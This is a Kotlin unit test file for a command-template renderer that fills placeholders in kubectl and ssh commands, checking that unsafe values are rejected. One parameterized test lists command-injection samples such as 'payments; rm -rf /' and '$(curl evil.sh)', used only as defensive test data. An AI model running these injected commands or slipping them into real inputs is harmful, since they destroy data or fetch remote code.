package com.amina.helloAlert.copilot.domain

import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import org.junit.jupiter.params.ParameterizedTest
import org.junit.jupiter.params.provider.ValueSource

class CommandTemplateTest {
    @Test
    fun `substitutes every placeholder syntax with safe values, everything else stays verbatim`() {
        val rendered =
            CommandTemplate.render(
                "kubectl -n <namespace> rollout restart deploy/{{ deployment }} --context \${CLUSTER} # <namespace>",
                mapOf("namespace" to "payments", "deployment" to "api-v2", "CLUSTER" to "prod-eu:1"),
            )

        assertEquals("kubectl -n payments rollout restart deploy/api-v2 --context prod-eu:1 # payments", rendered.text)
        assertEquals(mapOf("namespace" to "payments", "deployment" to "api-v2", "CLUSTER" to "prod-eu:1"), rendered.filled)
        assertEquals(emptyList<String>(), rendered.unfilled)
    }

    @Test
    fun `keeps placeholders without a value visible and reports them in template order`() {
        val rendered = CommandTemplate.render("ssh <host> 'journalctl -u {{unit}}'", mapOf("unit" to "nginx"))

        assertEquals("ssh <host> 'journalctl -u nginx'", rendered.text)
        assertEquals(listOf("host"), rendered.unfilled)
        assertEquals(listOf("host", "unit"), CommandTemplate.placeholders("ssh <host> 'journalctl -u {{unit}}' <host>"))
    }

    @ParameterizedTest
    @ValueSource(
        strings = [
            "payments; rm -rf /",
            "\$(curl evil.sh)",
            "`id`",
            "a|b",
            "a&&b",
            "a b",
            "a\nb",
            "'quoted'",
            "\"quoted\"",
            "a>b",
            "<other>",
            "{{x}}",
            "\${HOME}",
            "",
            "--force",
            "-rf",
            "a*",
            "~root",
            "a\\b",
            "naïve",
        ],
    )
    fun `an unsafe value never reaches the command and the placeholder stays visible`(value: String) {
        val rendered = CommandTemplate.render("kubectl -n <namespace> get pods", mapOf("namespace" to value))

        assertEquals("kubectl -n <namespace> get pods", rendered.text)
        assertEquals(listOf("namespace"), rendered.unfilled)
        assertFalse(CommandTemplate.isSafeValue(value))
    }

    @Test
    fun `values are limited to 200 characters of the allowed set`() {
        assertTrue(CommandTemplate.isSafeValue("a".repeat(200)))
        assertFalse(CommandTemplate.isSafeValue("a".repeat(201)))
        assertTrue(CommandTemplate.isSafeValue("svc.cluster.local:8080/path@v=1,2+3-4_5"))
    }

    @Test
    fun `substitution is a single pass, so a value cannot introduce a new placeholder`() {
        val rendered = CommandTemplate.render("echo <a> <b>", mapOf("a" to "b", "b" to "x"))

        assertEquals("echo b x", rendered.text)
    }
}
